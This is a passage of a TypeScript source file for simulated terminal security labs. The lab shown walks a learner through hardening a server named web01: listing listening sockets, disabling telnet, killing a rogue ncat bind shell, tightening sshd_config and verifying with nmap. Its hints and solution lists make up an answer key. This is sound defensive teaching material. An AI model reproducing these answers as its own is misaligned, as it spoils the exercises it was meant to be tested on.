      hints: ['Your key ~/.ssh/id_ed25519 is already authorised for the admin account.', 'The form is ssh user@host.', 'ssh admin@10.0.0.5'],
      check: (s) => s.events.some((e) => e.startsWith('ssh:web01:admin:')),
    },
    {
      id: 'listeners',
      text: 'On web01, list every listening TCP/UDP socket with the owning process (PID/program).',
      hints: ['netstat and ss both do this.', 'Flags: -t TCP, -u UDP, -l listening, -p process, -n numeric. Process names need root.', 'sudo netstat -tulpn'],
      check: (s) =>
        ran(s, 'netstat', (a, c) => c.machine === 'web01' && c.sudo && /l/.test(a.join('')) && /p/.test(a.join(''))) ||
        ran(s, 'ss', (a, c) => c.machine === 'web01' && c.sudo && /l/.test(a.join('')) && /p/.test(a.join(''))),
    },
    {
      id: 'telnet',
      text: 'Telnet sends credentials in cleartext. Stop the telnet service and disable it so it does not return at boot.',
      hints: ['Stopping a service is not enough: it would start again after a reboot.', 'systemctl can do both at once with disable --now.', 'sudo systemctl disable --now telnet'],
      check: (s) => !listening(s, 'web01', 23) && !s.world.machines.web01.units.telnet.enabled && !s.world.machines.web01.units.telnet.active,
    },
    {
      id: 'rogue',
      text: 'Something is listening on tcp/47012 that is not a managed service. Terminate that process.',
      hints: ['The netstat output shows the PID next to the port.', 'It is an ncat bind shell with PID 3921. kill it.', 'sudo kill -9 3921'],
      check: (s) => !listening(s, 'web01', 47012),
    },
    {
      id: 'sshd',
      text: 'Harden sshd: PermitRootLogin no and PasswordAuthentication no, then restart ssh so the running daemon uses them.',
      hints: [
        'Edit /etc/ssh/sshd_config. Check the current lines with grep first: one of them is commented out.',
        "sed -i can rewrite a line in place: sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config",
        "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config && sudo sed -i 's/^#PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config && sudo sshd -t && sudo systemctl restart ssh",
      ],
      check: (s) => {
        const conf = runningSshd(s, 'web01');
        return conf.permitrootlogin === 'no' && conf.passwordauthentication === 'no' && listening(s, 'web01', 22);
      },
    },
    {
      id: 'verify',
      text: 'Leave the server and rescan it from your workstation to confirm telnet is gone and SSH and the web ports still answer.',
      hints: ['Hardening is not finished until it is verified from the outside.', 'Type exit, then scan web01 again.', 'exit   then   nmap -sV 10.0.0.5'],
      check: (s) => {
        const last = events(s, 'nmap:ws01:10.0.0.5:tcp:').pop();
        if (!last) return false;
        const ports = last.split(':')[5].split(',');
        return ports.includes('22') && ports.includes('80') && !ports.includes('23') && !listening(s, 'web01', 47012);
      },
    },
  ],
  solution: [
    'ssh admin@10.0.0.5',
    'sudo netstat -tulpn',
    'sudo systemctl disable --now telnet',
    'sudo kill -9 3921',
    "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config",
    "sudo sed -i 's/^#PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config",
    'sudo sshd -t && sudo systemctl restart ssh',
    'exit',
    'nmap -sV 10.0.0.5',
  ],
};

export const terminalLabs = {
  'lab-nmap-recon': nmapRecon,
  'lab-iptables-host': iptablesHost,
  'lab-chmod-perms': chmodPerms,
  'lab-grep-bruteforce': grepBruteforce,
  'lab-dig-openssl': digOpenssl,
  'lab-ssh-netstat': sshNetstat,
} satisfies Record<string, TerminalLabData>;

export { targetsWeb01 };
